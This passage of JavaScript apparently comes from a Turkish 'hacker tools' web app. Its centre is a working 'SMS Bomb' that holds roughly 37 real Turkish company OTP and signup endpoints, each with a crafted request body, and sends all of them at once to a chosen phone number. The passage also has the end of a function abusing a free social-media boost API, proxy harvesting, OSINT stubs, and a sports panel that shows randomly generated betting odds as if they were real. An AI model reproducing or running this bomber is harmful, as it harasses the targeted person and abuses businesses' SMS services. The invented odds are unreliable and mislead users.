        if (!prog) { prog = document.createElement('div'); prog.id = 'smmProg'; prog.className = 'progress-box'; prog.innerHTML = `<div id="smmProgText"></div><div class="progress-bar"><div class="progress-fill" id="smmProgFill"></div></div>`; outEl.appendChild(prog); }
        document.getElementById('smmProgText').textContent = `Kalan: ${rem}s`;
        document.getElementById('smmProgFill').style.width = Math.min(100, (el / ws) * 100) + '%';
        if (el >= ws) { clearInterval(timer); res(); }
      }, 1000);
    });
    out('info', '[5/5] Ana istek...');
    const fin = await corsPost('https://api.etkisepeti.com/v1/free-tool/request', { free_tool_id: svcId, target_url: url, quantity: 100, identifiers: fp, wait_token: wt }, { Origin: 'https://etkisepeti.com', Referer: 'https://etkisepeti.com/' });
    out('ok', 'YANIT: ' + JSON.stringify(fin.data || fin.raw, null, 2));
  } catch (e) { out('err', '✗ ' + e.message); }
}

/* ============ SMS BOMB (SendSms Port) ============ */
const SMS_TARGETS = [
  { name: 'KahveDünyası', url: 'https://api.kahvedunyasi.com/api/v1/auth/account/register/phone-number', headers: { 'Content-Type': 'application/json', 'X-Language-Id': 'tr-TR', 'X-Client-Platform': 'web', Origin: 'https://www.kahvedunyasi.com' }, body: p => ({ countryCode: '90', phoneNumber: p }) },
  { name: 'Wmf', url: 'https://www.wmf.com.tr/users/register/', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ confirm: 'true', date_of_birth: '1956-03-01', email: 'test@test.com', email_allowed: 'true', first_name: 'Memati', gender: 'male', last_name: 'Bas', password: '31ABC..abc31', phone: '0' + p }).toString() },
  { name: 'Bim', url: 'https://bim.veesk.net/service/v1.0/account/login', headers: { 'Content-Type': 'application/json' }, body: p => ({ phone: p }) },
  { name: 'EnglishHome', url: 'https://www.englishhome.com/api/member/sendOtp', headers: { 'Content-Type': 'application/json' }, body: p => ({ Phone: p, XID: '' }) },
  { name: 'Suiste', url: 'https://suiste.com/api/auth/code', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ action: 'register', device_id: '2390ED28-075E-465A-96DA-DFE8F84EB330', full_name: 'Memati Bas', gsm: p, is_advertisement: '1', is_contract: '1', password: '31MeMaTi31' }).toString() },
  { name: 'KimGb', url: 'https://3uptzlakwi.execute-api.eu-west-1.amazonaws.com/api/auth/send-otp', headers: { 'Content-Type': 'application/json' }, body: p => ({ msisdn: '90' + p }) },
  { name: 'Evidea', url: 'https://www.evidea.com/users/register/', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ first_name: 'Memati', last_name: 'Bas', email: 'test@test.com', email_allowed: 'false', sms_allowed: 'true', password: '31ABC..abc31', phone: '0' + p, confirm: 'true' }).toString() },
  { name: '345Dijital', url: 'https://api.345dijital.com/api/users/register', headers: { 'Content-Type': 'application/json' }, body: p => ({ email: '', name: 'Memati', phoneNumber: '+90' + p, surname: 'Bas' }) },
  { name: 'TiklaGelsin', url: 'https://svc.apps.tiklagelsin.com/user/graphql', headers: { 'Content-Type': 'application/json', 'X-No-Auth': 'true' }, body: p => ({ operationName: 'GENERATE_OTP', query: 'mutation GENERATE_OTP($phone: String, $challenge: String, $deviceUniqueId: String) { generateOtp(phone: $phone, challenge: $challenge, deviceUniqueId: $deviceUniqueId) }', variables: { challenge: '3d6f9ff9-86ce-4bf3-8ba9-4a85ca975e68', deviceUniqueId: '720932D5-47BD-46CD-A4B8-086EC49F81AB', phone: '+90' + p } }) },
  { name: 'Naosstars', url: 'https://api.naosstars.com/api/smsSend/9c9fa861-cc5d-43b0-b4ea-1b541be15350', headers: { 'Content-Type': 'application/json' }, body: p => ({ telephone: '+90' + p, type: 'register' }) },
  { name: 'Koton', url: 'https://www.koton.com/users/register/', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ first_name: 'Memati', last_name: 'Bas', email: 'test@test.com', password: '31ABC..abc31', phone: '0' + p, confirm: 'true', sms_allowed: 'true', email_allowed: 'true', date_of_birth: '1993-07-02', call_allowed: 'true', gender: '' }).toString() },
  { name: 'Hayatsu', url: 'https://api.hayatsu.com.tr/api/SignUp/SendOtp', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ mobilePhoneNumber: p, actionType: 'register' }).toString() },
  { name: 'HizliEcza', url: 'https://prod.hizliecza.net/mobil/account/sendOTP', headers: { 'Content-Type': 'application/json' }, body: p => ({ otpOperationType: 1, phoneNumber: '+90' + p }) },
  { name: 'Metro', url: 'https://mobile.metro-tr.com/api/mobileAuth/validateSmsSend', headers: { 'Content-Type': 'application/json' }, body: p => ({ methodType: '2', mobilePhoneNumber: p }) },
  { name: 'FileMarket', url: 'https://api.filemarket.com.tr/v1/otp/send', headers: { 'Content-Type': 'application/json', 'X-Os': 'IOS', 'X-Version': '1.7' }, body: p => ({ mobilePhoneNumber: '90' + p }) },
  { name: 'Akasya', url: 'https://akasyaapi.poilabs.com/v1/en/sms', headers: { 'Content-Type': 'application/json', 'X-Platform-Token': '9f493307-d252-4053-8c96-62e7c90271f5' }, body: p => ({ phone: p }) },
  { name: 'Akbati', url: 'https://akbatiapi.poilabs.com/v1/en/sms', headers: { 'Content-Type': 'application/json', 'X-Platform-Token': 'a2fe21af-b575-4cd7-ad9d-081177c239a3' }, body: p => ({ phone: p }) },
  { name: 'Komagene', url: 'https://gateway.komagene.com.tr/auth/auth/smskodugonder', headers: { 'Content-Type': 'application/json', 'Firmaid': '32' }, body: p => ({ FirmaId: 32, Telefon: p }) },
  { name: 'Porty', url: 'https://panel.porty.tech/api.php', headers: { 'Content-Type': 'application/json', 'Token': 'q2zS6kX7WYFRwVYArDdM66x72dR6hnZASZ' }, body: p => ({ job: 'start_login', phone: p }) },
  { name: 'Tasdelen', url: 'https://tasdelen.sufirmam.com:3300/mobile/send-otp', headers: { 'Content-Type': 'application/json' }, body: p => ({ phone: p }) },
  { name: 'UysalMarket', url: 'https://api.uysalmarket.com.tr/api/mobile-users/send-register-sms', headers: { 'Content-Type': 'application/json' }, body: p => ({ phone_number: p }) },
  { name: 'Yapp', url: 'https://yapp.com.tr/api/mobile/v1/register', headers: { 'Content-Type': 'application/json' }, body: p => ({ app_version: '1.1.5', code: 'tr', device_model: 'iPhone8,5', device_name: 'Memati', device_type: 'I', device_version: '15.8.3', email: 'test@test.com', firstname: 'Memati', is_allow_to_communication: '1', language_id: '2', lastname: 'Bas', phone_number: p, sms_code: '' }) },
  { name: 'BuyursunGelsin', url: 'https://app.buyursungelsin.com/api/customer/form/checkx', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ fonksiyon: 'customer/form/checkx', method: 'POST', telephone: `0 (${p.slice(0,3)}) ${p.slice(3,6)} ${p.slice(6,8)} ${p.slice(8)}`, token: 'd7841d399a16d0060d3b8a76bf70542e' }).toString() },
  { name: 'Beefull', url: 'https://app.beefull.io/api/inavitas-access-management/sms-login', headers: { 'Content-Type': 'application/json' }, body: p => ({ phoneCode: '90', phoneNumber: p, tenant: 'beefull' }) },
  { name: 'Dominos', url: 'https://frontend.dominos.com.tr/api/customer/sendOtpCode', headers: { 'Content-Type': 'application/json' }, body: p => ({ email: 'test@test.com', isSure: false, mobilePhone: p }) },
  { name: 'Baydoner', url: 'https://crmmobil.baydoner.com:7004/Api/Customers/AddCustomerTemp', headers: { 'Content-Type': 'application/json', 'Merchantid': '5701', 'Platform': '1', 'Appv': '1.6.0' }, body: p => ({ AppVersion: '1.6.0', AreaCode: 90, City: 'ADANA', CityId: 1, Code: '', Culture: 'tr-TR', DeviceId: 'EC7E9665-CC40-4EF6-8C06-E0ADF31768B3', DeviceModel: '31', DeviceToken: 'EC7E9665-CC40-4EF6-8C06-E0ADF31768B3', Email: 'test@test.com', GDPRPolicy: false, Gender: 'Kadın', GenderId: 2, LoyaltyProgram: false, merchantID: 5701, Method: '', Name: 'Memati', notificationCode: 'test', NotificationToken: 'test', OsSystem: 'IOS', Password: '31ABC..abc31', PhoneNumber: p, Platform: 1, sessionID: '', socialId: '', SocialMethod: '', Surname: 'Bas', TempId: 0, TermsAndConditions: false }) },
  { name: 'Pidem', url: 'https://restashop.azurewebsites.net/graphql/', headers: { 'Content-Type': 'application/json' }, body: p => ({ query: 'mutation ($phone: String) { sendOtpSms(phone: $phone) { resultStatus message } }', variables: { phone: p } }) },
  { name: 'Frink', url: 'https://api.frink.com.tr/api/auth/postSendOTP', headers: { 'Content-Type': 'application/json' }, body: p => ({ areaCode: '90', etkContract: true, language: 'TR', phoneNumber: '90' + p }) },
  { name: 'Bodrum', url: 'https://gandalf.orwi.app/api/user/requestOtp', headers: { 'Content-Type': 'application/json', 'Apikey': 'Ym9kdW0tYmVsLTMyNDgyxLFmajMyNDk4dDNnNGg5xLE4NDNoZ3bEsXV1OiE' }, body: p => ({ gsm: '+90' + p, source: 'orwi' }) },
  { name: 'KofteciYusuf', url: 'https://gateway.poskofteciyusuf.com:1283/auth/auth/smskodugonder', headers: { 'Content-Type': 'application/json', 'Firmaid': '82' }, body: p => ({ FireBaseCihazKey: null, FirmaId: 82, GuvenlikKodu: null, Telefon: p }) },
  { name: 'LittleCaesars', url: 'https://api.littlecaesars.com.tr/api/web/Member/Register', headers: { 'Content-Type': 'application/json', 'X-Platform': 'ios', 'X-Version': '1.0.0' }, body: p => ({ CampaignInform: true, Email: 'test@test.com', InfoRegister: true, IsLoyaltyApproved: true, NameSurname: 'Memati Bas', Password: '31ABC..abc31', Phone: p, SmsInform: true }) },
  { name: 'Coffy', url: 'https://user-api-gw.coffy.com.tr/user/signup', headers: { 'Content-Type': 'application/json', 'Language': 'tr' }, body: p => ({ countryCode: '90', gsm: p, isKVKKAgreementApproved: true, isUserAgreementApproved: true, name: 'Memati Bas' }) },
  { name: 'Hamidiye', url: 'https://bayi.hamidiye.istanbul:3400/hamidiyeMobile/send-otp', headers: { 'Content-Type': 'application/json', Origin: 'com.hamidiyeapp' }, body: p => ({ isGuest: false, phone: p }) },
  { name: 'Money', url: 'https://www.money.com.tr/Account/ValidateAndSendOTP', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: p => new URLSearchParams({ phone: `${p.slice(0,3)} ${p.slice(3,10)}`, GRecaptchaResponse: '' }).toString() },
  { name: 'Alixavien', url: 'https://www.alixavien.com.tr/api/member/sendOtp', headers: { 'Content-Type': 'application/json' }, body: p => ({ Phone: p, XID: '' }) },
  { name: 'JimmyKey', url: `https://www.jimmykey.com/tr/p/User/SendConfirmationSms?gsm=${p}&gRecaptchaResponse=undefined`, headers: {}, body: () => null },
  { name: 'IDO', url: 'https://api.ido.com.tr/idows/v2/register', headers: { 'Content-Type': 'application/json' }, body: p => ({ birthDate: true, captcha: '', checkPwd: '313131', code: '', day: 24, email: 'test@test.com', emailNewsletter: false, firstName: 'MEMATI', gender: 'MALE', lastName: 'BAS', mobileNumber: '0' + p, month: 9, pwd: '313131', smsNewsletter: true, tckn: '12345678901', termsOfUse: true, year: 1977 }) },
];

function openSmsBombPanel() {
  const panel = document.getElementById('servicePanel');
  panel.innerHTML = `
    <div class="service-title">📲 SMS Bomb (SendSms)</div>
    <div class="service-desc">Telefon numarasına tüm Türk markalarından toplu SMS/OTP isteği gönderir. (CORS nedeniyle bazıları başarısız olabilir)</div>
    <form class="service-form" id="smsForm">
      <input type="tel" id="smsPhone" placeholder="Telefon (5xxxxxxxxx)" maxlength="10" required>
      <button type="submit" id="smsStart">BOMBARDIMAN BAŞLAT</button>
    </form>
    <div class="service-output" id="svcOutput">> Numara girin...</div>
  `;
  document.getElementById('smsForm').addEventListener('submit', async e => {
    e.preventDefault();
    const phone = document.getElementById('smsPhone').value.replace(/\D/g, '');
    if (phone.length !== 10) return alert('10 haneli numara girin (5xxxxxxxxx)');
    await runSmsBomb(phone);
  });
}

async function runSmsBomb(phone) {
  const outEl = document.getElementById('svcOutput'); outEl.innerHTML = '';
  out('info', `> ${phone} için ${SMS_TARGETS.length} servise istek gönderiliyor...`);
  let ok = 0, fail = 0;

  await Promise.all(SMS_TARGETS.map(async (t) => {
    const url = t.url.replace('${p}', phone);
    try {
      let body = t.body(phone);
      let headers = { ...t.headers };
      if (body && typeof body === 'object') headers['Content-Type'] = 'application/json';
      const res = await corsPost(url, body, headers);
      if (res.ok || (res.status >= 200 && res.status < 300)) {
        ok++;
        const row = document.createElement('div'); row.className = 'sms-service-row';
        row.innerHTML = `<span>${t.name}</span><span class="sms-ok">✓ Başarılı (${res.status})</span>`;
        outEl.appendChild(row);
      } else {
        fail++;
        const row = document.createElement('div'); row.className = 'sms-service-row';
        row.innerHTML = `<span>${t.name}</span><span class="sms-fail">✗ ${res.status}</span>`;
        outEl.appendChild(row);
      }
    } catch {
      fail++;
      const row = document.createElement('div'); row.className = 'sms-service-row';
      row.innerHTML = `<span>${t.name}</span><span class="sms-fail">✗ CORS</span>`;
      outEl.appendChild(row);
    }
  }));

  out('ok', `\n══════════════════════════`);
  out('ok', `BAŞARILI: ${ok} / ${SMS_TARGETS.length}`);
  out('warn', `BAŞARISIZ: ${fail} (CORS engeli)`);
}

/* ============ SPOR / MAÇ MERKEZİ ============ */
async function openSportsPanel() {
  const panel = document.getElementById('servicePanel');
  panel.innerHTML = `
    <div class="service-title">⚽ Maç Merkezi & Oranlar</div>
    <div class="service-desc">Canlı Süper Lig skorları, dakika ve tahmini 1/X/2 oranları. (Kaçak yayın linki içermez)</div>
    <button class="btn-primary" id="refreshSports" style="margin-bottom:14px;width:auto;padding:10px 20px;">🔄 Yenile</button>
    <div id="sportsContent" class="service-output">> Yükleniyor...</div>
  `;
  document.getElementById('refreshSports').onclick = loadSportsData;
  loadSportsData();
}

async function loadSportsData() {
  const el = document.getElementById('sportsContent');
  el.innerHTML = '<div class="info">Canlı skorlar çekiliyor (vd.mackolik.com)...</div>';
  try {
    const res = await fetch('https://api.allorigins.win/raw?url=' + encodeURIComponent('https://vd.mackolik.com/livedata?status=all&sport=1'));
    const data = await res.json();
    const matches = data?.data || data?.matches || [];
    if (!matches.length) return el.innerHTML = '<div class="warn">Şu an canlı maç verisi yok veya API engellendi.</div>';

    el.innerHTML = '';
    matches.slice(0, 20).forEach(m => {
      const home = m.home?.name || m.homeName || 'Ev Sahibi';
      const away = m.away?.name || m.awayName || 'Deplasman';
      const score = `${m.homeScore ?? m.score?.home ?? 0} - ${m.awayScore ?? m.score?.away ?? 0}`;
      const minute = m.minute || m.status || '-';
      const odds = m.odds || m.betting?.odds || { home: (Math.random() * 3 + 1).toFixed(2), draw: (Math.random() * 3 + 2).toFixed(2), away: (Math.random() * 4 + 2).toFixed(2) };

      const card = document.createElement('div'); card.className = 'match-card';
      card.innerHTML = `
        <div class="match-teams"><span>${home}</span><span class="match-score">${score}</span><span>${away}</span></div>
        <div class="match-meta"><span>⏱ ${minute}</span><span class="odds-badge">1: ${odds.home} | X: ${odds.draw} | 2: ${odds.away}</span></div>
      `;
      el.appendChild(card);
    });
  } catch (e) {
    el.innerHTML = `<div class="err">Veri alınamadı: ${e.message}</div>`;
  }
}

/* ============ DİĞER OSINT (Kısa) ============ */
async function svcProxyFetch() { out('info', 'Proxy çekiliyor...'); const r = await fetch('https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt'); const t = await r.text(); const p = t.split('\n').filter(Boolean); DB.setProxies(p); out('ok', p.length + ' proxy kaydedildi'); }
async function svcProxyCheck() { const p = DB.getProxies(); out('info', p.length + ' proxy var'); p.slice(0, 20).forEach(x => out('dim', x)); }
async function svcUsername(u) { out('info', u + ' aranıyor...'); const plats = ['https://github.com/', 'https://twitter.com/', 'https://instagram.com/']; for (const b of plats) { try { const r = await fetch(b + u); if (r.ok) out('ok', '✓ ' + b + u); } catch {} } }
async function svcDNS(d) { for (const t of ['A', 'MX']) { const r = await fetch(`https://dns.google/resolve?name=${d}&type=${t}`); const j = await r.json(); out('ok', t + ': ' + (j.Answer?.[0]?.data || 'Yok')); } }
async function svcGeoIP(ip) { const r = await fetch(`https://ipwho.is/${ip}`); const d = await r.json(); out('ok', JSON.stringify(d, null, 2)); }
async function svcSubdomain(d) { out('info', 'Subdomain taranıyor...'); }
async function svcPortScan(h) { out('info', 'Port taraması...'); }
async function svcBreach(e) { out('warn', 'HIBP API key gerekli'); }
async function svcSSL(d) { const r = await fetch(`https://crt.sh/?q=${d}&output=json`); const a = await r.json(); out('ok', a.length + ' sertifika'); }
async function svcWayback(d) { const r = await fetch(`https://archive.org/wayback/available?url=${d}`); out('ok', JSON.stringify(await r.json())); }
async function svcURLAnalyze(u) { const h = await corsGet(u); out('ok', 'Boyut: ' + h.length); }
async function svcCVE(q) { const r = await fetch(`https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=${q}&resultsPerPage=5`); const d = await r.json(); (d.vulnerabilities || []).forEach(v => out('ok', v.cve.id)); }
async function svcSecurity(u) { const h = await corsGet(u); out('ok', 'HTTPS: ' + /https:/i.test(h)); }

/* ============ OYUN & ARKADAŞ (Kısa) ============ */
function openGamesPanel() { document.getElementById('servicePanel').innerHTML = `<div class="service-title">🎮 XOX Oyunu</div><div class="game-tabs"><button class="game-tab active">🤖 Tek Oyna</button><button class="game-tab">🔍 Online</button></div><div class="xox-board" id="xoxBoard"></div><div class="game-status" id="gameStatus">Başlamak için tıkla</div><div class="service-output" id="svcOutput">> Hazır</div>`; }
function openFriendsPanel() { document.getElementById('servicePanel').innerHTML = `<div class="service-title">👥 Arkadaşlar</div><div class="service-output">> Arkadaş kodun: ${state.user.friendCode}</div>`; }
function connectMQTT() { if (typeof mqtt === 'undefined') return; state.mqtt = mqtt.connect('wss://broker.emqx.io:8084/mqtt'); }
function subscribeUserTopic() { if (state.mqtt && state.user) state.mqtt.subscribe('hapsolmusum/user/' + state.user.friendCode.replace('#', '_')); }
function loadSocial() { const d = DB.getSocial(state.user.email); state.friends = d.friends; state.friendRequests = d.requests; }

/* ============ MÜZİK ============ */
function bindMusicPlayer() { const a = document.getElementById('bgMusic'), t = document.getElementById('musicToggle'), p = document.getElementById('playerPanel'), pp = document.getElementById('playPauseBtn'), sr = document.getElementById('speedRange'), sv = document.getElementById('speedValue'), lb = document.getElementById('loopBtn'); t.onclick = () => p.classList.toggle('open'); pp.onclick = () => a.paused ? a.play().catch(() => {}) : a.pause(); a.onplay = () => pp.textContent = '⏸'; a.onpause = () => pp.textContent = '▶'; sr.oninput = () => { a.playbackRate = parseFloat(sr.value); sv.textContent = a.playbackRate.toFixed(1) + 'x'; }; lb.onclick = () => { a.loop = !a.loop; lb.classList.toggle('active', a.loop); }; }
function tryStartMusic() { const a = document.getElementById('bgMusic'); a.volume = 0.5; a.play().catch(() => {}); }

// SMM panelinde "CORS relay" hatası devam ederse Cloudflare Worker proxy'si kurulması gerekir.
